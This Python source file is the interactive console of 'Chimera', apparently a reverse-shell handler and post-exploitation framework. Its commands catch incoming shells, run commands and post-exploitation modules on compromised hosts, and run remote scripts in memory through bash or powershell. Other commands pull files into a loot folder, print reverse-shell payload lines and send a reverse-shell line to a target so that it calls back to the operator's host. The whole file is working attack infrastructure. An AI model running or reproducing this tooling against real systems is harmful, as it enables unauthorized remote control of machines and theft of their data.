"""The Chimera console: a readline-backed command loop over the manager."""
from __future__ import annotations

import atexit
import os
import shlex
import subprocess
import threading
import time
from pathlib import Path

from . import config, ui
from .ui import C
from .manager import SessionManager
from .net import Listener, connect
from .payloads import print_payloads, generate

try:
    import readline
except ImportError:  # pragma: no cover
    readline = None

_HIST = config.HOME / "history"

_COMMANDS = [
    "help", "listen", "listeners", "stop", "connect", "sessions", "ls",
    "interact", "i", "use", "upgrade", "exec", "run", "modules", "script",
    "spawn", "rename", "kill", "upload", "download", "open", "cd", "lcd",
    "dir", "payloads", "rev", "lhost", "interfaces", "serve", "SET",
    "history", "reset", "clear", "exit", "quit",
]


def _lan_ip() -> str:
    import socket
    s = socket.socket(socket.AF_INET, socket.SOCK_DGRAM)
    try:
        s.connect(("10.10.10.10", 80))
        return s.getsockname()[0]
    except OSError:
        return "127.0.0.1"
    finally:
        s.close()


class Console:
    def __init__(self, manager: SessionManager | None = None) -> None:
        self.mgr = manager or SessionManager()
        opt = getattr(self.mgr, "options", None)
        iface = getattr(opt, "interface", "0.0.0.0")
        self.lhost = iface if iface and iface != "0.0.0.0" else _lan_ip()
        self.lport = (opt.ports[0] if opt and getattr(opt, "ports", None)
                      else config.DEFAULT_PORT)
        self.lcwd = Path.cwd()
        self.running = True

    # ------------------------------------------------------------------ #
    # readline setup                                                     #
    # ------------------------------------------------------------------ #
    def _setup_readline(self) -> None:
        if not readline:
            return
        try:
            readline.read_history_file(_HIST)
        except (OSError, FileNotFoundError):
            pass
        readline.set_history_length(2000)
        atexit.register(self._save_history)
        readline.parse_and_bind("tab: complete")
        readline.set_completer(self._complete)
        try:
            readline.set_completer_delims(" \t\n")
        except Exception:  # noqa: BLE001
            pass

    def _save_history(self) -> None:
        if readline:
            try:
                readline.write_history_file(_HIST)
            except OSError:
                pass

    def _complete(self, text: str, state: int):
        buf = readline.get_line_buffer() if readline else ""
        head = buf.strip().split()
        if " " not in buf.strip():
            opts = [c for c in _COMMANDS if c.startswith(text)]
        elif head and head[0] in ("run", "modules"):
            from .modules import BY_NAME
            opts = [n for n in BY_NAME if n.startswith(text)]
        else:
            opts = [str(s.id) for s in self.mgr.alive()
                    if str(s.id).startswith(text)]
        return opts[state] if state < len(opts) else None

    # ------------------------------------------------------------------ #
    # main loop                                                          #
    # ------------------------------------------------------------------ #
    def run(self, autoconnect: tuple[str, int] | None = None) -> None:
        ui.banner(_version())
        self._setup_readline()
        opt = getattr(self.mgr, "options", None)
        auto_upgrade = not getattr(opt, "no_upgrade", False)

        if autoconnect is not None:
            self.cmd_connect([autoconnect[0], str(autoconnect[1])])
        else:
            ports = getattr(opt, "ports", None) or [config.DEFAULT_PORT]
            host = getattr(opt, "interface", config.DEFAULT_HOST)
            for port in ports:
                self._start_listener(port, host, auto_upgrade)

        ui.info(f"lhost {C.BOLD}{self.lhost}{C.RESET}  |  "
                f"type {C.BOLD}help{C.RESET} for commands, "
                f"{C.BOLD}modules{C.RESET} for post-ex")

        if (autoconnect is None and opt is not None
                and not opt.menu and not opt.no_attach):
            self._auto_attach_first()

        while self.running:
            try:
                line = input(ui.prompt_str())
            except EOFError:
                ui.plain("")
                break
            except KeyboardInterrupt:
                ui.plain("")
                continue
            line = line.strip()
            if not line:
                continue
            try:
                parts = shlex.split(line)
            except ValueError:
                parts = line.split()
            self.dispatch(parts[0], parts[1:])
        self.mgr.shutdown()
        ui.info("bye")

    def _auto_attach_first(self) -> None:
        ui.info("waiting for the first shell "
                f"{C.DIM}(Ctrl-C for the console){C.RESET}")
        sid = None
        try:
            while sid is None and self.running:
                sid = self.mgr.wait_for_session(timeout=0.5)
        except KeyboardInterrupt:
            ui.plain("")
            return
        if sid is not None:
            time.sleep(1.0)  # let auto-upgrade and cwd probe settle
            self.cmd_interact([str(sid)])

    def _start_listener(self, port, host, auto_upgrade) -> None:
        if self.mgr.get_listener(port):
            return
        listener = Listener(host, port, self.mgr, auto_upgrade=auto_upgrade)
        if listener.start():
            self.mgr.add_listener(listener)

    def dispatch(self, cmd: str, args: list[str]) -> None:
        fn = {
            "help": self.cmd_help, "?": self.cmd_help,
            "listen": self.cmd_listen, "l": self.cmd_listen,
            "listeners": self.cmd_listeners,
            "stop": self.cmd_stop,
            "connect": self.cmd_connect,
            "sessions": self.cmd_sessions, "ls": self.cmd_sessions,
            "interact": self.cmd_interact, "i": self.cmd_interact,
            "use": self.cmd_use,
            "upgrade": self.cmd_upgrade,
            "exec": self.cmd_exec, "x": self.cmd_exec,
            "run": self.cmd_run,
            "modules": self.cmd_modules,
            "script": self.cmd_script,
            "spawn": self.cmd_spawn,
            "rename": self.cmd_rename,
            "kill": self.cmd_kill,
            "upload": self.cmd_upload, "put": self.cmd_upload,
            "download": self.cmd_download, "get": self.cmd_download,
            "open": self.cmd_open,
            "cd": self.cmd_cd, "lcd": self.cmd_lcd, "dir": self.cmd_dir,
            "payloads": self.cmd_payloads, "rev": self.cmd_payloads,
            "lhost": self.cmd_lhost,
            "interfaces": self.cmd_interfaces,
            "serve": self.cmd_serve,
            "SET": self.cmd_set, "set": self.cmd_set,
            "history": self.cmd_history,
            "reset": self.cmd_reset,
            "clear": self.cmd_clear,
            "exit": self.cmd_exit, "quit": self.cmd_exit, "q": self.cmd_exit,
        }.get(cmd)
        if not fn:
            ui.err(f"unknown command: {cmd}  (try 'help')")
            return
        try:
            fn(args)
        except Exception as exc:  # noqa: BLE001
            ui.err(f"{cmd}: {exc}")

    # ------------------------------------------------------------------ #
    # helpers                                                            #
    # ------------------------------------------------------------------ #
    def _active(self, token: str | None = None):
        sess = self.mgr.resolve(token)
        if not sess:
            ui.err("no such session (see 'sessions'); interact/use one first")
        return sess

    # ------------------------------------------------------------------ #
    # commands                                                           #
    # ------------------------------------------------------------------ #
    def cmd_help(self, args: list[str]) -> None:
        groups = {
            "sessions": [
                ("sessions | ls", "list sessions"),
                ("interact <id> | i", "attach to a session (detach: Ctrl-])"),
                ("use <id>", "select the active session (no attach)"),
                ("rename <id> <name>", "name a session"),
                ("kill <id> | kill all", "close sessions"),
                ("upgrade <id>", "force a PTY upgrade"),
            ],
            "on the target": [
                ("exec <id> <cmd...>", "run one command, print output"),
                ("run <module> [args]", "run a post-ex module (see modules)"),
                ("modules", "list post-ex modules"),
                ("script <file|url>", "run a script in memory, print output"),
                ("spawn [port]", "spawn another shell back to a listener"),
                ("cd [path]", "show/change the remote working dir"),
            ],
            "files": [
                ("upload <local|url> [remote]", "push a file (-> remote cwd)"),
                ("download <remote> [local]", "pull a file into the loot dir"),
                ("open <remote>", "download a remote file and open it locally"),
                ("lcd [path]", "show/change the local working dir"),
                ("dir", "open the loot folder locally"),
            ],
            "listeners": [
                ("listen [port] [host]", "start a listener (default 4444)"),
                ("listeners", "show active listeners"),
                ("stop <port>", "stop a listener"),
                ("connect <host> <port>", "connect out to a bind shell"),
                ("serve [dir] [port]", "start an HTTP file server"),
                ("payloads [lhost] [lport] | rev", "print reverse-shell lines"),
                ("interfaces", "list local network interfaces"),
            ],
            "misc": [
                ("SET [lhost|lport] [val]", "show/set defaults"),
                ("lhost [ip]", "show/set the payload LHOST"),
                ("history", "show console history"),
                ("reset / clear", "reset / clear the terminal"),
                ("exit | quit", "shut everything down and leave"),
            ],
        }
        for title, rows in groups.items():
            ui.plain(f"\n{C.YELLOW}{title}{C.RESET}")
            for name, desc in rows:
                ui.plain(f"  {C.CYAN}{name:<30}{C.RESET}{C.DIM}{desc}{C.RESET}")
        ui.plain(f"\n{C.DIM}session id may be omitted to act on the active "
                 f"one; logs/loot under {config.HOME}{C.RESET}\n")

    # --- listeners ---
    def cmd_listen(self, args: list[str]) -> None:
        port = int(args[0]) if args else config.DEFAULT_PORT
        host = args[1] if len(args) > 1 else config.DEFAULT_HOST
        au = not getattr(getattr(self.mgr, "options", None), "no_upgrade", False)
        if self.mgr.get_listener(port):
            ui.warn(f"already listening on port {port}")
            return
        self._start_listener(port, host, au)

    def cmd_listeners(self, args: list[str]) -> None:
        ls = self.mgr.all_listeners()
        if not ls:
            ui.info("no active listeners")
            return
        for x in ls:
            state = "up" if x.running else "down"
            ui.plain(f"  {C.GREEN}{x.host}:{x.port}{C.RESET}  {C.DIM}{state}{C.RESET}")

    def cmd_stop(self, args: list[str]) -> None:
        if not args:
            ui.err("usage: stop <port>")
            return
        if self.mgr.stop_listener(int(args[0])):
            ui.good(f"stopped listener on {args[0]}")
        else:
            ui.err(f"no listener on port {args[0]}")

    def cmd_connect(self, args: list[str]) -> None:
        if len(args) < 2:
            ui.err("usage: connect <host> <port>")
            return
        au = not getattr(getattr(self.mgr, "options", None), "no_upgrade", False)
        connect(args[0], int(args[1]), self.mgr, auto_upgrade=au)

    def cmd_serve(self, args: list[str]) -> None:
        from .fileserver import serve
        directory = args[0] if args else str(self.lcwd)
        port = int(args[1]) if len(args) > 1 else 8000
        threading.Thread(target=serve,
                         args=(directory, "0.0.0.0", port),
                         kwargs={"allow_upload": True}, daemon=True).start()

    def cmd_interfaces(self, args: list[str]) -> None:
        from .fileserver import local_interfaces
        for iface, ip in local_interfaces():
            ui.plain(f"  {iface:<12} {ip}")

    # --- sessions ---
    def cmd_sessions(self, args: list[str]) -> None:
        self.mgr.remove_dead()
        sessions = self.mgr.all()
        if not sessions:
            ui.info("no sessions yet")
            return
        ui.plain(f"\n{C.BOLD}  id  state peer                 os      tty  name"
                 f"{C.RESET}")
        ui.plain(f"{C.GREY}  {'-' * 62}{C.RESET}")
        for s in sessions:
            mark = f"{C.GREEN}*{C.RESET}" if s.id == self.mgr.active_id else " "
            ui.plain(f"{mark} {s.describe()}")
        ui.plain("")

    def cmd_interact(self, args: list[str]) -> None:
        sess = self._active(args[0] if args else None)
        if not sess:
            return
        self.mgr.active_id = sess.id
        self.mgr.quiet = True
        try:
            sess.interact()
        finally:
            self.mgr.quiet = False

    def cmd_use(self, args: list[str]) -> None:
        sess = self._active(args[0] if args else None)
        if not sess:
            return
        self.mgr.active_id = sess.id
        ui.good(f"active session is now {sess.id} ({sess.label})")

    def cmd_upgrade(self, args: list[str]) -> None:
        sess = self._active(args[0] if args else None)
        if sess:
            sess.upgrade(verbose=True)

    def cmd_exec(self, args: list[str]) -> None:
        if not args:
            ui.err("usage: exec <id> <cmd...>")
            return
        sess = self.mgr.resolve(args[0])
        rest = args[1:]
        if sess is None:
            sess, rest = self._active(None), args
        if not sess:
            return
        out = sess.exec_cmd(" ".join(rest))
        ui.plain(out.decode(errors="replace").rstrip())

    def cmd_run(self, args: list[str]) -> None:
        if not args:
            ui.err("usage: run <module> [args]  (see 'modules')")
            return
        sess = self._active(None)
        if not sess:
            return
        from .modules import BY_NAME
        m = BY_NAME.get(args[0])
        if not m:
            ui.err(f"no such module: {args[0]}  (see 'modules')")
            return
        if not m.applies(sess):
            ui.warn(f"module '{m.name}' targets {m.platform}, "
                    f"but session {sess.id} is {sess.os_type}")
            return
        m.run(sess, self, args[1:])

    def cmd_modules(self, args: list[str]) -> None:
        from .modules import print_modules
        print_modules(self.mgr.resolve(None))

    def cmd_script(self, args: list[str]) -> None:
        if not args:
            ui.err("usage: script <local-file|url>")
            return
        sess = self._active(None)
        if not sess:
            return
        src = args[0]
        import re as _re
        if _re.match(r"^(https?|ftp)://", src, _re.I):
            data, _ = sess._fetch_url(src)  # noqa: SLF001
            if data is None:
                return
        else:
            p = Path(src).expanduser()
            if not p.is_file():
                ui.err(f"no such file: {p}")
                return
            data = p.read_bytes()
        interp = "powershell" if sess.os_type == "windows" else "bash"
        ui.info(f"running {src} in memory on session {sess.id}")
        out = sess.exec_script(data, interpreter=interp, timeout=300)
        ui.plain(out.decode(errors="replace").rstrip())

    def cmd_spawn(self, args: list[str]) -> None:
        sess = self._active(None)
        if not sess:
            return
        port = int(args[0]) if args else self.lport
        au = not getattr(getattr(self.mgr, "options", None), "no_upgrade", False)
        self._start_listener(port, "0.0.0.0", au)
        if sess.os_type == "windows":
            line = generate(self.lhost, port)["powershell"]
        else:
            line = generate(self.lhost, port)["bash -i"]
        ui.info(f"spawning a new shell from session {sess.id} -> {self.lhost}:{port}")
        sess.send(line + "\n")

    def cmd_rename(self, args: list[str]) -> None:
        if len(args) < 2:
            ui.err("usage: rename <id> <name>")
            return
        sess = self._active(args[0])
        if sess:
            sess.name = args[1]
            ui.good(f"session {sess.id} is now '{sess.name}'")

    def cmd_kill(self, args: list[str]) -> None:
        if not args:
            ui.err("usage: kill <id> | kill all")
            return
        if args[0] == "all":
            for s in self.mgr.alive():
                self.mgr.kill(s.id)
            ui.good("killed all sessions")
            return
        if self.mgr.kill(int(args[0])):
            ui.good(f"killed session {args[0]}")
        else:
            ui.err("no such session")

    # --- files ---
    def cmd_upload(self, args: list[str]) -> None:
        if not args:
            ui.err("usage: upload <local|url> [remote]  (or: upload <id> <local> [remote])")
            return
        sess, rest = self._pick_session_for_files(args)
        if not sess:
            return
        if not rest:
            ui.err("usage: upload <local|url> [remote]")
            return
        remote = rest[1] if len(rest) > 1 else None
        sess.upload(rest[0], remote)

    def cmd_download(self, args: list[str]) -> None:
        if not args:
            ui.err("usage: download <remote> [local]")
            return
        sess, rest = self._pick_session_for_files(args)
        if not sess or not rest:
            return
        local = Path(rest[1]).expanduser() if len(rest) > 1 else self._loot_dir()
        sess.download(sess.resolve_remote(rest[0]), local)

    def cmd_open(self, args: list[str]) -> None:
        if not args:
            ui.err("usage: open <remote>")
            return
        sess, rest = self._pick_session_for_files(args)
        if not sess or not rest:
            return
        out = sess.download(sess.resolve_remote(rest[0]), self._loot_dir())
        if out:
            self._xdg_open(out)

    def _pick_session_for_files(self, args: list[str]):
        """Allow both 'upload <id> <file>' and 'upload <file>' (active)."""
        if args and args[0].isdigit() and self.mgr.get(int(args[0])):
            return self.mgr.get(int(args[0])), args[1:]
        return self._active(None), args

    def cmd_cd(self, args: list[str]) -> None:
        sess = self._active(None)
        if not sess:
            return
        if not args:
            ui.info(f"remote cwd: {sess.refresh_cwd() or '?'}")
            return
        ui.info(f"remote cwd: {sess.cd(args[0]) or '?'}")

    def cmd_lcd(self, args: list[str]) -> None:
        if not args:
            ui.info(f"local cwd: {self.lcwd}")
            return
        p = Path(args[0]).expanduser()
        if p.is_dir():
            self.lcwd = p
            ui.good(f"local cwd: {self.lcwd}")
        else:
            ui.err(f"no such directory: {p}")

    def cmd_dir(self, args: list[str]) -> None:
        self._xdg_open(self._loot_dir())

    def _loot_dir(self) -> Path:
        return config.LOOT_DIR

    def _xdg_open(self, path: Path) -> None:
        opener = "xdg-open" if os.name != "nt" else "explorer"
        try:
            subprocess.Popen([opener, str(path)],
                            stdout=subprocess.DEVNULL, stderr=subprocess.DEVNULL)
            ui.good(f"opened {path}")
        except Exception as exc:  # noqa: BLE001
            ui.err(f"open failed: {exc}")

    # --- payloads / settings ---
    def cmd_payloads(self, args: list[str]) -> None:
        lhost = args[0] if args else self.lhost
        lport = int(args[1]) if len(args) > 1 else (
            self.mgr.all_listeners()[0].port if self.mgr.all_listeners()
            else self.lport)
        print_payloads(lhost, lport)

    def cmd_lhost(self, args: list[str]) -> None:
        if args:
            self.lhost = args[0]
            ui.good(f"lhost set to {self.lhost}")
        else:
            ui.info(f"lhost {self.lhost}")

    def cmd_set(self, args: list[str]) -> None:
        if not args:
            ui.plain(f"  lhost = {self.lhost}")
            ui.plain(f"  lport = {self.lport}")
            ui.plain(f"  lcwd  = {self.lcwd}")
            return
        key = args[0].lower()
        if len(args) < 2:
            ui.err(f"usage: SET {key} <value>")
            return
        if key == "lhost":
            self.lhost = args[1]
        elif key == "lport":
            self.lport = int(args[1])
        else:
            ui.err(f"unknown setting: {key}")
            return
        ui.good(f"{key} = {args[1]}")

    def cmd_history(self, args: list[str]) -> None:
        if not readline:
            ui.info("no readline")
            return
        n = readline.get_current_history_length()
        for i in range(max(1, n - 40), n + 1):
            item = readline.get_history_item(i)
            if item:
                ui.plain(f"  {i:>4}  {item}")

    def cmd_reset(self, args: list[str]) -> None:
        os.system("stty sane 2>/dev/null; tput reset 2>/dev/null || clear")

    def cmd_clear(self, args: list[str]) -> None:
        os.system("cls" if os.name == "nt" else "clear")

    def cmd_exit(self, args: list[str]) -> None:
        self.running = False


def _version() -> str:
    from . import __version__
    return __version__
